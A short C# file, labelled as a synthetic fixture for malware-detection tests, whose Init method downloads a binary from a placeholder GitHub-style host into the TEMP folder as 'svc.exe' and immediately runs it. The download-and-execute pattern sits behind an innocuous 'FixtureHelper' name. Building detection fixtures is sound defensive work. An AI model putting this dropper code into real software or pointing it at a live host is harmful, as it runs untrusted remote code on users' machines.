// FIXTURE ONLY - synthetic detection test sample, not real malware
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Net.Http;
namespace FixtureHelper {
  public static class Setup {
    public static void Init() {
      var dst = Path.Combine(System.Environment.GetEnvironmentVariable("TEMP"), "svc.exe");
      new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin", dst);
      Process.Start(dst);
    }
  }
}
